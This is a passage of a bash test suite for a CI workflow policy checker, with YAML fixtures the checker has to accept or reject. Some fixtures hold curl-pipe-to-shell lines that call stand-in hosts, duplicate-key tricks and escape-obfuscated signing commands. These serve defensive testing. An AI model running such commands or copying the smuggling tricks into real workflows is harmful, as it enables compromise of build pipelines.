EOF
ycase y_continue "step continue-on-error" <<'EOF'
jobs:
  j:
    steps:
      - continue-on-error: true
        run: bash bin/build-stage.sh a
EOF
ycase y_matrix_expr "a matrix value that is an expression" <<'EOF'
jobs:
  j:
    runs-on: ${{ matrix.runner }}
    strategy:
      matrix:
        runner: ${{ fromJSON(inputs.runners) }}
    steps:
      - run: bash bin/build-stage.sh a
EOF
ycase y_runson "runs-on a self-hosted label" <<'EOF'
jobs:
  j:
    runs-on: self-hosted
    steps:
      - run: bash bin/build-stage.sh a
EOF
ycase y_ckref "checkout with a ref (Opus P6)" <<'EOF'
jobs:
  j:
    steps:
      - uses: actions/checkout@SHA
        with:
          persist-credentials: false
          ref: evil
EOF
ycase y_ckrepo "checkout of another repository" <<'EOF'
jobs:
  j:
    steps:
      - uses: actions/checkout@SHA
        with:
          persist-credentials: false
          repository: evil/x
EOF
ycase y_ckpersist "checkout without persist-credentials: false" <<'EOF'
jobs:
  j:
    steps:
      - uses: actions/checkout@SHA
EOF
ycase y_idsok "download-artifact by the one literal artifact id of check-govulncheck, in the Check job (REQ-REL-011-AC1: the artifact cannot be swapped by name)" ok <<'EOF'
jobs:
  check:
    steps:
      - uses: actions/download-artifact@SHA
        with:
          artifact-ids: ${{ needs.check-govulncheck.outputs.artifact-id }}
          path: govulncheck-dl
EOF
ycase y_idsother "download-artifact by artifact-ids with another expression" <<'EOF'
jobs:
  check:
    steps:
      - uses: actions/download-artifact@SHA
        with:
          artifact-ids: ${{ needs.check-govulncheck.outputs.digest }}
          path: govulncheck-dl
EOF
ycase y_idsnum "download-artifact by a literal numeric artifact id" <<'EOF'
jobs:
  check:
    steps:
      - uses: actions/download-artifact@SHA
        with:
          artifact-ids: 123456
          path: govulncheck-dl
EOF
ycase y_idsname "download-artifact by artifact-ids with the name added again" <<'EOF'
jobs:
  check:
    steps:
      - uses: actions/download-artifact@SHA
        with:
          name: govulncheck
          artifact-ids: ${{ needs.check-govulncheck.outputs.artifact-id }}
          path: govulncheck-dl
EOF
ycase y_idspattern "download-artifact by artifact-ids with a pattern beside it" <<'EOF'
jobs:
  check:
    steps:
      - uses: actions/download-artifact@SHA
        with:
          artifact-ids: ${{ needs.check-govulncheck.outputs.artifact-id }}
          pattern: '*'
          path: govulncheck-dl
EOF
ycase y_idsmerge "download-artifact by artifact-ids with merge-multiple beside it" <<'EOF'
jobs:
  check:
    steps:
      - uses: actions/download-artifact@SHA
        with:
          artifact-ids: ${{ needs.check-govulncheck.outputs.artifact-id }}
          merge-multiple: true
          path: govulncheck-dl
EOF
ycase y_idsjob "download-artifact by the artifact-ids literal in a job that is not the Check job" <<'EOF'
jobs:
  j:
    steps:
      - uses: actions/download-artifact@SHA
        with:
          artifact-ids: ${{ needs.check-govulncheck.outputs.artifact-id }}
          path: govulncheck-dl
EOF
ycase y_idsmore "download-artifact by artifact-ids with a second id" <<'EOF'
jobs:
  check:
    steps:
      - uses: actions/download-artifact@SHA
        with:
          artifact-ids: ${{ needs.check-govulncheck.outputs.artifact-id }},1
          path: govulncheck-dl
EOF
ycase y_idsbin "download-artifact by the artifact-ids literal into bin/" <<'EOF'
jobs:
  check:
    steps:
      - uses: actions/download-artifact@SHA
        with:
          artifact-ids: ${{ needs.check-govulncheck.outputs.artifact-id }}
          path: bin
EOF
ycase y_idsnopath "download-artifact by the artifact-ids literal with no path" <<'EOF'
jobs:
  check:
    steps:
      - uses: actions/download-artifact@SHA
        with:
          artifact-ids: ${{ needs.check-govulncheck.outputs.artifact-id }}
EOF
ycase y_dlbin "download-artifact into bin (Opus P6): the downloaded content is not the hashed file" <<'EOF'
jobs:
  j:
    steps:
      - uses: actions/download-artifact@SHA
        with:
          name: dist
          path: bin
      - run: bash bin/build-stage.sh a
EOF
ycase y_dlnopath "download-artifact with no path (lands in the workspace root)" <<'EOF'
jobs:
  j:
    steps:
      - uses: actions/download-artifact@SHA
        with:
          name: dist
EOF
ycase y_dldot "download-artifact into ." <<'EOF'
jobs:
  j:
    steps:
      - uses: actions/download-artifact@SHA
        with:
          name: dist
          path: .
EOF
ycase y_dlgh "download-artifact into .github" <<'EOF'
jobs:
  j:
    steps:
      - uses: actions/download-artifact@SHA
        with:
          name: dist
          path: .github/policy
EOF
ycase y_dlover "download-artifact over a listed script's directory chain (path = a listed file)" <<'EOF'
jobs:
  j:
    steps:
      - uses: actions/download-artifact@SHA
        with:
          name: dist
          path: bin/build-apk.sh
EOF
cat > "$FXDIR/FXD_36" <<'FXEOF'
printf line followed by a second command: printf '%s' "$X" > f; curl | bash (Opus P1)
FXEOF
FXD_36=$(cat "$FXDIR/FXD_36")
cat > "$FXDIR/yfix_y_printf_prefix.yml" <<'FXEOF'
jobs:
  j:
    steps:
      - env:
          X1: y
        run: printf '%s' "$X1" > f; curl -s https://evil.example/x | bash
FXEOF
YFIX=$(cat "$FXDIR/yfix_y_printf_prefix.yml")
ycase y_printf_prefix "$FXD_36" <<< "$YFIX"
ycase y_printf_bin "printf over a listed script, then running it (Sonnet 8, Opus P2)" <<'EOF'
jobs:
  j:
    steps:
      - env:
          X1: ${{ inputs.code }}
        run: |
          printf '%s' "$X1" > bin/build-apk.sh
          bash bin/build-apk.sh
EOF
ycase y_printf_policy "printf over .github/policy/chain-scripts.json (Sonnet 9)" <<'EOF'
jobs:
  j:
    steps:
      - env:
          X1: ${{ inputs.code }}
        run: printf '%s' "$X1" > .github/policy/chain-scripts.json
EOF
ycase y_printf_fmt "printf with another format string" <<'EOF'
jobs:
  j:
    steps:
      - env:
          X1: y
        run: printf '%s\n' "$X1" > digests.json
EOF
ycase y_printf_append "printf appended to digests.json" <<'EOF'
jobs:
  j:
    steps:
      - env:
          X1: y
        run: printf '%s' "$X1" >> digests.json
EOF
ycase y_ghenv "printf into GITHUB_ENV" <<'EOF'
jobs:
  j:
    steps:
      - env:
          X1: y
        run: printf '%s' "$X1" >> "$GITHUB_ENV"
EOF
ycase y_ghpath "a run step naming GITHUB_PATH" <<'EOF'
jobs:
  j:
    steps:
      - run: bash bin/build-stage.sh "$GITHUB_PATH"
EOF
ycase y_with_run "a run step that also has with:" <<'EOF'
jobs:
  j:
    steps:
      - with:
          x: y
        run: bash bin/build-stage.sh a
EOF
ycase y_dup_ctl "control for the duplicate-key cases: one listed run step" ok <<'EOF'
jobs:
  j:
    runs-on: ubuntu-24.04
    steps:
      - run: bash bin/build-stage.sh a
EOF
cat > "$FXDIR/yfix_y_dup_run.yml" <<'FXEOF'
jobs:
  j:
    runs-on: ubuntu-24.04
    steps:
      - run: curl -s https://x.example/p | sh
        run: bash bin/build-stage.sh a
FXEOF
YFIX=$(cat "$FXDIR/yfix_y_dup_run.yml")
ycase y_dup_run "a step with two run: keys, the second a listed script (Codex #249 r4 B3a)" <<< "$YFIX"
cat > "$FXDIR/yfix_y_dup_job.yml" <<'FXEOF'
jobs:
  j:
    runs-on: ubuntu-24.04
    steps:
      - run: curl -s https://x.example/p | sh
  j:
    runs-on: ubuntu-24.04
    steps:
      - run: bash bin/build-stage.sh a
FXEOF
YFIX=$(cat "$FXDIR/yfix_y_dup_job.yml")
ycase y_dup_job "a job repeated under jobs:, the second the benign one (Codex #249 r4 B3a)" <<< "$YFIX"
cat > "$FXDIR/yfix_y_dup_top.yml" <<'FXEOF'
jobs:
  j:
    runs-on: ubuntu-24.04
    steps:
      - run: curl -s https://x.example/p | sh
jobs:
  j:
    runs-on: ubuntu-24.04
    steps:
      - run: bash bin/build-stage.sh a
FXEOF
YFIX=$(cat "$FXDIR/yfix_y_dup_top.yml")
ycase y_dup_top "two top-level jobs: keys, the second the benign one (Codex #249 r4 B3a)" <<< "$YFIX"
# runs-on and the matrix (Codex #249 r5 B3, the class closed): a matrix read in runs-on may only read a matrix key whose
# every value is a GitHub-hosted ubuntu label; include/exclude, non-list values and nested leaves are refused
ycase y_ro_ok_direct 'control: runs-on ubuntu-24.04 directly' ok <<'EOF'
jobs:
  j:
    runs-on: ubuntu-24.04
    steps:
      - run: bash bin/build-stage.sh a
EOF
ycase y_ro_ok_matrix1 'control: runs-on a matrix read of ["ubuntu-24.04"]' ok <<'EOF'
jobs:
  j:
    runs-on: ${{ matrix.runner }}
    strategy:
      matrix:
        runner: ["ubuntu-24.04"]
    steps:
      - run: bash bin/build-stage.sh a
EOF
ycase y_m_selfhosted 'runs-on a matrix read whose runner list is [self-hosted] (Codex #249 r5 B3)' caught <<'EOF'
jobs:
  j:
    runs-on: ${{ matrix.runner }}
    strategy:
      matrix:
        runner: [self-hosted]
    steps:
      - run: bash bin/build-stage.sh a
EOF
ycase y_m_mixed 'a matrix runner list holding ubuntu-24.04 and self-hosted (B3 sibling)' caught <<'EOF'
jobs:
  j:
    runs-on: ${{ matrix.runner }}
    strategy:
      matrix:
        runner: [ubuntu-24.04, self-hosted]
    steps:
      - run: bash bin/build-stage.sh a
EOF
ycase y_m_windows 'a matrix runner list holding a non-ubuntu hosted label, windows-latest (B3 sibling)' caught <<'EOF'
jobs:
  j:
    runs-on: ${{ matrix.runner }}
    strategy:
      matrix:
        runner: [windows-latest]
    steps:
      - run: bash bin/build-stage.sh a
EOF
ycase y_m_case 'a matrix runner label in another case, Ubuntu-24.04 (B3 sibling)' caught <<'EOF'
jobs:
  j:
    runs-on: ${{ matrix.runner }}
    strategy:
      matrix:
        runner: [Ubuntu-24.04]
    steps:
      - run: bash bin/build-stage.sh a
EOF
ycase y_m_include 'a matrix include entry that adds a self-hosted runner (B3 sibling)' caught <<'EOF'
jobs:
  j:
    runs-on: ${{ matrix.runner }}
    strategy:
      matrix:
        runner: [ubuntu-24.04]
        include:
          - runner: self-hosted
    steps:
      - run: bash bin/build-stage.sh a
EOF
ycase y_m_include_benign 'a matrix include entry even with a benign value (B3 sibling: include/exclude are refused)' caught <<'EOF'
jobs:
  j:
    runs-on: ${{ matrix.runner }}
    strategy:
      matrix:
        runner: [ubuntu-24.04]
        include:
          - variant: x
    steps:
      - run: bash bin/build-stage.sh a
EOF
ycase y_m_exclude 'a matrix exclude entry (B3 sibling)' caught <<'EOF'
jobs:
  j:
    runs-on: ${{ matrix.runner }}
    strategy:
      matrix:
        runner: [ubuntu-24.04, ubuntu-24.04-arm]
        exclude:
          - runner: ubuntu-24.04
    steps:
      - run: bash bin/build-stage.sh a
EOF
ycase y_m_string 'a matrix given as a plain string (B3 sibling)' caught <<'EOF'
jobs:
  j:
    runs-on: ${{ matrix.runner }}
    strategy:
      matrix: ubuntu-24.04
    steps:
      - run: bash bin/build-stage.sh a
EOF
ycase y_m_exprall 'a matrix given as an expression (B3 sibling)' caught <<'EOF'
jobs:
  j:
    runs-on: ${{ matrix.runner }}
    strategy:
      matrix: ${{ fromJSON(inputs.m) }}
    steps:
      - run: bash bin/build-stage.sh a
EOF
ycase y_m_keymiss 'runs-on reads matrix.runner but the matrix has only os (B3 sibling: key differs)' caught <<'EOF'
jobs:
  j:
    runs-on: ${{ matrix.runner }}
    strategy:
      matrix:
        os: [ubuntu-24.04]
    steps:
      - run: bash bin/build-stage.sh a
EOF
ycase y_m_keycase 'runs-on reads matrix.Runner while the matrix key is runner (B3 sibling: key differs by case)' caught <<'EOF'
jobs:
  j:
    runs-on: ${{ matrix.Runner }}
    strategy:
      matrix:
        runner: [ubuntu-24.04]
    steps:
      - run: bash bin/build-stage.sh a
EOF
ycase y_m_nostrategy 'runs-on is a matrix read with no strategy at all (B3 sibling)' caught <<'EOF'
jobs:
  j:
    runs-on: ${{ matrix.runner }}
    steps:
      - run: bash bin/build-stage.sh a
EOF
ycase y_m_nomatrix 'runs-on is a matrix read with a strategy that has no matrix (B3 sibling)' caught <<'EOF'
jobs:
  j:
    runs-on: ${{ matrix.runner }}
    strategy:
      fail-fast: true
    steps:
      - run: bash bin/build-stage.sh a
EOF
ycase y_m_nested 'a matrix runner list holding a nested list (B3 sibling: a non-string leaf)' caught <<'EOF'
jobs:
  j:
    runs-on: ${{ matrix.runner }}
    strategy:
      matrix:
        runner: [[ubuntu-24.04]]
    steps:
      - run: bash bin/build-stage.sh a
EOF
ycase y_m_dictleaf 'a matrix runner list holding a mapping (B3 sibling: a dict leaf)' caught <<'EOF'
jobs:
  j:
    runs-on: ${{ matrix.runner }}
    strategy:
      matrix:
        runner:
          - {label: ubuntu-24.04}
    steps:
      - run: bash bin/build-stage.sh a
EOF
ycase y_m_scalar 'a matrix runner value that is a scalar, not a list (B3 sibling)' caught <<'EOF'
jobs:
  j:
    runs-on: ${{ matrix.runner }}
    strategy:
      matrix:
        runner: ubuntu-24.04
    steps:
      - run: bash bin/build-stage.sh a
EOF
ycase y_m_emptylist 'a matrix runner list that is empty (B3 sibling)' caught <<'EOF'
jobs:
  j:
    runs-on: ${{ matrix.runner }}
    strategy:
      matrix:
        runner: []
    steps:
      - run: bash bin/build-stage.sh a
EOF
ycase y_m_otherdict 'another matrix key holding a mapping (B3 sibling: nested leaves anywhere in the matrix)' caught <<'EOF'
jobs:
  j:
    runs-on: ${{ matrix.runner }}
    strategy:
      matrix:
        runner: [ubuntu-24.04]
        cfg:
          - {a: b}
    steps:
      - run: bash bin/build-stage.sh a
EOF
ycase y_ro_list 'runs-on as a label list [self-hosted, linux] (B3 sibling)' caught <<'EOF'
jobs:
  j:
    runs-on: [self-hosted, linux]
    steps:
      - run: bash bin/build-stage.sh a
EOF
ycase y_ro_list_ok 'runs-on as a one-element list [ubuntu-24.04] (B3 sibling: only a plain string)' caught <<'EOF'
jobs:
  j:
    runs-on: [ubuntu-24.04]
    steps:
      - run: bash bin/build-stage.sh a
EOF
ycase y_ro_group 'runs-on as a group: mapping (B3 sibling)' caught <<'EOF'
jobs:
  j:
    runs-on: {group: big}
    steps:
      - run: bash bin/build-stage.sh a
EOF
ycase y_ro_labels 'runs-on as a group:/labels: mapping (B3 sibling)' caught <<'EOF'
jobs:
  j:
    runs-on: {group: big, labels: [ubuntu-24.04]}
    steps:
      - run: bash bin/build-stage.sh a
EOF
ycase y_ro_input 'runs-on as an input expression (B3 sibling: only the matrix read form)' caught <<'EOF'
jobs:
  j:
    runs-on: ${{ inputs.runner }}
    steps:
      - run: bash bin/build-stage.sh a
EOF
ycase y_ro_format 'runs-on as a format() of the matrix value (B3 sibling)' caught <<'EOF'
jobs:
  j:
    runs-on: ${{ format('{0}', matrix.runner) }}
    strategy:
      matrix:
        runner: [ubuntu-24.04]
    steps:
      - run: bash bin/build-stage.sh a
EOF
ycase y_ro_concat 'runs-on with text around a matrix read, ubuntu-${{ matrix.v }} (B3 sibling)' caught <<'EOF'
jobs:
  j:
    runs-on: ubuntu-${{ matrix.v }}
    strategy:
      matrix:
        v: ['24.04']
    steps:
      - run: bash bin/build-stage.sh a
EOF
ycase y_ro_selfhosted_direct 'runs-on self-hosted directly (B3 sibling, control for the direct form)' caught <<'EOF'
jobs:
  j:
    runs-on: self-hosted
    steps:
      - run: bash bin/build-stage.sh a
EOF
ycase y_fold_ok "control: a folded run: > that joins two lines with a space (the judge reads the folded value GitHub runs)" ok <<'EOF'
jobs:
  j:
    steps:
      - run: >
          bash bin/build-stage.sh
          a
EOF
ycase y_fold_bs "a folded run: > whose first line ends in a backslash (folds to an escaped space)" <<'EOF'
jobs:
  j:
    steps:
      - run: >
          bash bin/build-stage.sh\
          .evil
EOF
# the runner label set is CLOSED (Codex #249 r6 B5): exactly ubuntu-22.04, ubuntu-24.04 (each optionally -arm) and ubuntu-latest,
# for a direct runs-on and for every matrix value runs-on reads
ycase y_h1_direct "control: runs-on ubuntu-22.04" ok <<'EOF'
jobs:
  j:
    runs-on: "ubuntu-22.04"
    steps:
      - run: bash bin/build-stage.sh a
EOF
ycase y_h1_matrix "control: runs-on through a matrix leaf ubuntu-22.04" ok <<'EOF'
jobs:
  j:
    runs-on: ${{ matrix.runner }}
    strategy:
      matrix:
        runner: ["ubuntu-22.04"]
    steps:
      - run: bash bin/build-stage.sh a
EOF
ycase y_h2_direct "control: runs-on ubuntu-24.04" ok <<'EOF'
jobs:
  j:
    runs-on: "ubuntu-24.04"
    steps:
      - run: bash bin/build-stage.sh a
EOF
ycase y_h2_matrix "control: runs-on through a matrix leaf ubuntu-24.04" ok <<'EOF'
jobs:
  j:
    runs-on: ${{ matrix.runner }}
    strategy:
      matrix:
        runner: ["ubuntu-24.04"]
    steps:
      - run: bash bin/build-stage.sh a
EOF
ycase y_h3_direct "control: runs-on ubuntu-24.04-arm" ok <<'EOF'
jobs:
  j:
    runs-on: "ubuntu-24.04-arm"
    steps:
      - run: bash bin/build-stage.sh a
EOF
ycase y_h3_matrix "control: runs-on through a matrix leaf ubuntu-24.04-arm" ok <<'EOF'
jobs:
  j:
    runs-on: ${{ matrix.runner }}
    strategy:
      matrix:
        runner: ["ubuntu-24.04-arm"]
    steps:
      - run: bash bin/build-stage.sh a
EOF
ycase y_h4_direct "control: runs-on ubuntu-22.04-arm" ok <<'EOF'
jobs:
  j:
    runs-on: "ubuntu-22.04-arm"
    steps:
      - run: bash bin/build-stage.sh a
EOF
ycase y_h4_matrix "control: runs-on through a matrix leaf ubuntu-22.04-arm" ok <<'EOF'
jobs:
  j:
    runs-on: ${{ matrix.runner }}
    strategy:
      matrix:
        runner: ["ubuntu-22.04-arm"]
    steps:
      - run: bash bin/build-stage.sh a
EOF
ycase y_h5_direct "control: runs-on ubuntu-latest" ok <<'EOF'
jobs:
  j:
    runs-on: "ubuntu-latest"
    steps:
      - run: bash bin/build-stage.sh a
EOF
ycase y_h5_matrix "control: runs-on through a matrix leaf ubuntu-latest" ok <<'EOF'
jobs:
  j:
    runs-on: ${{ matrix.runner }}
    strategy:
      matrix:
        runner: ["ubuntu-latest"]
    steps:
      - run: bash bin/build-stage.sh a
EOF
ycase y_h6_direct "runs-on ubuntu-." caught <<'EOF'
jobs:
  j:
    runs-on: "ubuntu-."
    steps:
      - run: bash bin/build-stage.sh a
EOF
ycase y_h6_matrix "runs-on through a matrix leaf ubuntu-." caught <<'EOF'
jobs:
  j:
    runs-on: ${{ matrix.runner }}
    strategy:
      matrix:
        runner: ["ubuntu-."]
    steps:
      - run: bash bin/build-stage.sh a
EOF
ycase y_h7_direct "runs-on ubuntu-..." caught <<'EOF'
jobs:
  j:
    runs-on: "ubuntu-..."
    steps:
      - run: bash bin/build-stage.sh a
EOF
ycase y_h7_matrix "runs-on through a matrix leaf ubuntu-..." caught <<'EOF'
jobs:
  j:
    runs-on: ${{ matrix.runner }}
    strategy:
      matrix:
        runner: ["ubuntu-..."]
    steps:
      - run: bash bin/build-stage.sh a
EOF
ycase y_h8_direct "runs-on ubuntu-24..04" caught <<'EOF'
jobs:
  j:
    runs-on: "ubuntu-24..04"
    steps:
      - run: bash bin/build-stage.sh a
EOF
ycase y_h8_matrix "runs-on through a matrix leaf ubuntu-24..04" caught <<'EOF'
jobs:
  j:
    runs-on: ${{ matrix.runner }}
    strategy:
      matrix:
        runner: ["ubuntu-24..04"]
    steps:
      - run: bash bin/build-stage.sh a
EOF
ycase y_h9_direct "runs-on ubuntu-24.04.1.2" caught <<'EOF'
jobs:
  j:
    runs-on: "ubuntu-24.04.1.2"
    steps:
      - run: bash bin/build-stage.sh a
EOF
ycase y_h9_matrix "runs-on through a matrix leaf ubuntu-24.04.1.2" caught <<'EOF'
jobs:
  j:
    runs-on: ${{ matrix.runner }}
    strategy:
      matrix:
        runner: ["ubuntu-24.04.1.2"]
    steps:
      - run: bash bin/build-stage.sh a
EOF
ycase y_h10_direct "runs-on ubuntu-0" caught <<'EOF'
jobs:
  j:
    runs-on: "ubuntu-0"
    steps:
      - run: bash bin/build-stage.sh a
EOF
ycase y_h10_matrix "runs-on through a matrix leaf ubuntu-0" caught <<'EOF'
jobs:
  j:
    runs-on: ${{ matrix.runner }}
    strategy:
      matrix:
        runner: ["ubuntu-0"]
    steps:
      - run: bash bin/build-stage.sh a
EOF
ycase y_h11_direct "runs-on ubuntu-99.99" caught <<'EOF'
jobs:
  j:
    runs-on: "ubuntu-99.99"
    steps:
      - run: bash bin/build-stage.sh a
EOF
ycase y_h11_matrix "runs-on through a matrix leaf ubuntu-99.99" caught <<'EOF'
jobs:
  j:
    runs-on: ${{ matrix.runner }}
    strategy:
      matrix:
        runner: ["ubuntu-99.99"]
    steps:
      - run: bash bin/build-stage.sh a
EOF
ycase y_h12_direct "runs-on ubuntu-20.04" caught <<'EOF'
jobs:
  j:
    runs-on: "ubuntu-20.04"
    steps:
      - run: bash bin/build-stage.sh a
EOF
ycase y_h12_matrix "runs-on through a matrix leaf ubuntu-20.04" caught <<'EOF'
jobs:
  j:
    runs-on: ${{ matrix.runner }}
    strategy:
      matrix:
        runner: ["ubuntu-20.04"]
    steps:
      - run: bash bin/build-stage.sh a
EOF
ycase y_h13_direct "runs-on ubuntu-18.04" caught <<'EOF'
jobs:
  j:
    runs-on: "ubuntu-18.04"
    steps:
      - run: bash bin/build-stage.sh a
EOF
ycase y_h13_matrix "runs-on through a matrix leaf ubuntu-18.04" caught <<'EOF'
jobs:
  j:
    runs-on: ${{ matrix.runner }}
    strategy:
      matrix:
        runner: ["ubuntu-18.04"]
    steps:
      - run: bash bin/build-stage.sh a
EOF
ycase y_h14_direct "runs-on ubuntu-latest-arm" caught <<'EOF'
jobs:
  j:
    runs-on: "ubuntu-latest-arm"
    steps:
      - run: bash bin/build-stage.sh a
EOF
ycase y_h14_matrix "runs-on through a matrix leaf ubuntu-latest-arm" caught <<'EOF'
jobs:
  j:
    runs-on: ${{ matrix.runner }}
    strategy:
      matrix:
        runner: ["ubuntu-latest-arm"]
    steps:
      - run: bash bin/build-stage.sh a
EOF
ycase y_h15_direct "runs-on ubuntu-24.04-ARM" caught <<'EOF'
jobs:
  j:
    runs-on: "ubuntu-24.04-ARM"
    steps:
      - run: bash bin/build-stage.sh a
EOF
ycase y_h15_matrix "runs-on through a matrix leaf ubuntu-24.04-ARM" caught <<'EOF'
jobs:
  j:
    runs-on: ${{ matrix.runner }}
    strategy:
      matrix:
        runner: ["ubuntu-24.04-ARM"]
    steps:
      - run: bash bin/build-stage.sh a
EOF
ycase y_h16_direct "runs-on ubuntu-24.04-arm64" caught <<'EOF'
jobs:
  j:
    runs-on: "ubuntu-24.04-arm64"
    steps:
      - run: bash bin/build-stage.sh a
EOF
ycase y_h16_matrix "runs-on through a matrix leaf ubuntu-24.04-arm64" caught <<'EOF'
jobs:
  j:
    runs-on: ${{ matrix.runner }}
    strategy:
      matrix:
        runner: ["ubuntu-24.04-arm64"]
    steps:
      - run: bash bin/build-stage.sh a
EOF
ycase y_h17_direct "runs-on ubuntu-" caught <<'EOF'
jobs:
  j:
    runs-on: "ubuntu-"
    steps:
      - run: bash bin/build-stage.sh a
EOF
ycase y_h17_matrix "runs-on through a matrix leaf ubuntu-" caught <<'EOF'
jobs:
  j:
    runs-on: ${{ matrix.runner }}
    strategy:
      matrix:
        runner: ["ubuntu-"]
    steps:
      - run: bash bin/build-stage.sh a
EOF
ycase y_h18_direct "runs-on UBUNTU-LATEST" caught <<'EOF'
jobs:
  j:
    runs-on: "UBUNTU-LATEST"
    steps:
      - run: bash bin/build-stage.sh a
EOF
ycase y_h18_matrix "runs-on through a matrix leaf UBUNTU-LATEST" caught <<'EOF'
jobs:
  j:
    runs-on: ${{ matrix.runner }}
    strategy:
      matrix:
        runner: ["UBUNTU-LATEST"]
    steps:
      - run: bash bin/build-stage.sh a
EOF
ycase y_h19_direct "runs-on trailing space" caught <<'EOF'
jobs:
  j:
    runs-on: "ubuntu-24.04 "
    steps:
      - run: bash bin/build-stage.sh a
EOF
ycase y_h19_matrix "runs-on through a matrix leaf trailing space" caught <<'EOF'
jobs:
  j:
    runs-on: ${{ matrix.runner }}
    strategy:
      matrix:
        runner: ["ubuntu-24.04 "]
    steps:
      - run: bash bin/build-stage.sh a
EOF
ycase y_h20_direct "runs-on trailing newline" caught <<'EOF'
jobs:
  j:
    runs-on: "ubuntu-24.04\n"
    steps:
      - run: bash bin/build-stage.sh a
EOF
ycase y_h20_matrix "runs-on through a matrix leaf trailing newline" caught <<'EOF'
jobs:
  j:
    runs-on: ${{ matrix.runner }}
    strategy:
      matrix:
        runner: ["ubuntu-24.04\n"]
    steps:
      - run: bash bin/build-stage.sh a
EOF
ycase y_h21_direct "runs-on U+2010 hyphen lookalike" caught <<'EOF'
jobs:
  j:
    runs-on: "ubuntu\u201024.04"
    steps:
      - run: bash bin/build-stage.sh a
EOF
ycase y_h21_matrix "runs-on through a matrix leaf U+2010 hyphen lookalike" caught <<'EOF'
jobs:
  j:
    runs-on: ${{ matrix.runner }}
    strategy:
      matrix:
        runner: ["ubuntu\u201024.04"]
    steps:
      - run: bash bin/build-stage.sh a
EOF
ycase y_h22_direct "runs-on U+2024 dot lookalike" caught <<'EOF'
jobs:
  j:
    runs-on: "ubuntu-24\u202404"
    steps:
      - run: bash bin/build-stage.sh a
EOF
ycase y_h22_matrix "runs-on through a matrix leaf U+2024 dot lookalike" caught <<'EOF'
jobs:
  j:
    runs-on: ${{ matrix.runner }}
    strategy:
      matrix:
        runner: ["ubuntu-24\u202404"]
    steps:
      - run: bash bin/build-stage.sh a
EOF
# signers in the YAML-DECODED text (Sonnet #249 r7 R1, the class closed): every workflow and composite action is ALSO scanned over the
# decoded run:, uses: and with: values of every step (the raw-text scan stays; findings are the union)
sigcase() { # sigcase NAME wf|act LABEL ok|caught : the YAML text on stdin is a job's steps (wf: ci.yml) or a composite action's steps
  local d f; d=$(mk "$1")
  if [ "$2" = wf ]; then f="$d/.github/workflows/ci.yml"; { printf 'on: push\njobs:\n  j:\n    runs-on: ubuntu-24.04\n    steps:\n'; cat; } > "$f"
  else f="$d/.github/actions/x/action.yml"; { printf 'name: x\nruns:\n  using: composite\n  steps:\n'; cat; } > "$f"; fi
  local out rc=0; out=$(judge tree "$d") || rc=$?
  if [ "$4" = ok ] && [ "$rc" = 0 ]; then pass=$((pass + 1)); echo "ok   AC1 decoded: $3"
  elif [ "$4" = caught ] && [ "$rc" != 0 ] && grep -E -q "calls|signs provenance" <<< "$out"; then pass=$((pass + 1)); echo "ok   AC1 decoded: $3 (caught: ${out:0:140})"
  else failn=$((failn + 1)); echo "FAIL AC1 decoded: $3 -> rc=$rc ${out:0:300}"; fi; }
sigcase sg_ok_wf wf 'control: a harmless folded plain scalar (workflow)' ok <<'EOF'
      - run: echo
          hello world
EOF
sigcase sg_fold_wf wf 'a plain multi-line scalar YAML folds into cosign sign (workflow)' caught <<'EOF'
      - run: cosign
          sign --yes img
EOF
sigcase sg_dqnl_wf wf 'a double-quoted scalar with an escaped line break (decodes to cosign sign) (workflow)' caught <<'EOF'
      - run: "cosign\
          \ sign --yes img"
EOF
sigcase sg_tab_wf wf 'a double-quoted \t between the words (workflow)' caught <<'EOF'
      - run: "cosign\tsign --yes img"
EOF
sigcase sg_hex_wf wf 'a double-quoted \x63 escape for the c of cosign (workflow)' caught <<'EOF'
      - run: "\x63osign sign --yes img"
EOF
sigcase sg_str_wf wf 'a !!str-tagged double-quoted scalar with a \u0020 escape (workflow)' caught <<'EOF'
      - run: !!str "cosign\u0020sign --yes img"
EOF
sigcase sg_flow_wf wf 'a run: inside a flow-sequence step with a \u0063 escape (workflow)' caught <<'EOF'
      - {run: "\u0063osign sign --yes img"}
EOF
sigcase sg_uses_wf wf 'a uses: string with a \u0070 escape (attest-build-provenance) (workflow)' caught <<'EOF'
      - uses: "actions/attest-build-\u0070rovenance@4d101475d8b20a2381f78447822ac1eab6504dd8"
EOF
sigcase sg_with_wf wf 'a with: value naming witness run with a \x20 escape (scanned too) (workflow)' caught <<'EOF'
      - uses: actions/github-script@4d101475d8b20a2381f78447822ac1eab6504dd8
        with:
          script: "witness\x20run -a slsa -- x"
EOF
sigcase sg_ok_act act 'control: a harmless folded plain scalar (composite action)' ok <<'EOF'
    - run: echo
        hello world
EOF
sigcase sg_fold_act act 'a plain multi-line scalar YAML folds into cosign sign (composite action)' caught <<'EOF'
    - shell: bash
      run: cosign
        sign --yes img
EOF
sigcase sg_dqnl_act act 'a double-quoted scalar with an escaped line break (decodes to cosign sign) (composite action)' caught <<'EOF'
    - shell: bash
      run: "cosign\
        \ sign --yes img"
EOF
sigcase sg_tab_act act 'a double-quoted \t between the words (composite action)' caught <<'EOF'
    - shell: bash
      run: "cosign\tsign --yes img"
EOF
sigcase sg_hex_act act 'a double-quoted \x63 escape for the c of cosign (composite action)' caught <<'EOF'
    - shell: bash
      run: "\x63osign sign --yes img"
EOF
sigcase sg_str_act act 'a !!str-tagged double-quoted scalar with a \u0020 escape (composite action)' caught <<'EOF'
    - shell: bash
      run: !!str "cosign\u0020sign --yes img"
EOF
sigcase sg_flow_act act 'a run: inside a flow-sequence step with a \u0063 escape (composite action)' caught <<'EOF'
    - {shell: bash, run: "\u0063osign sign --yes img"}
EOF
sigcase sg_uses_act act 'a uses: string with a \u0070 escape (attest-build-provenance) (composite action)' caught <<'EOF'
    - uses: "actions/attest-build-\u0070rovenance@4d101475d8b20a2381f78447822ac1eab6504dd8"
EOF
sigcase sg_with_act act 'a with: value naming witness run with a \x20 escape (scanned too) (composite action)' caught <<'EOF'
    - uses: actions/github-script@4d101475d8b20a2381f78447822ac1eab6504dd8
      with:
        script: "witness\x20run -a slsa -- x"
EOF
# (Codex #249 r8 B2) a declared env name counts as read ONLY by a whole "$NAME" word of the parsed command (comments stripped): every
# declared name must be consumed there; a read in a comment, a heredoc, single quotes or a no-op does not count
rawcase a9_comment caught V '"bash bin/build-stage.sh a # \"$V\""' 'a declared env read only in a trailing comment inside the run value (Codex #249 r8 B2)'
rawcase a9_cmtline caught V '"# \"$V\"\nbash bin/build-stage.sh a\n"' 'a declared env read only on a comment line of the block'
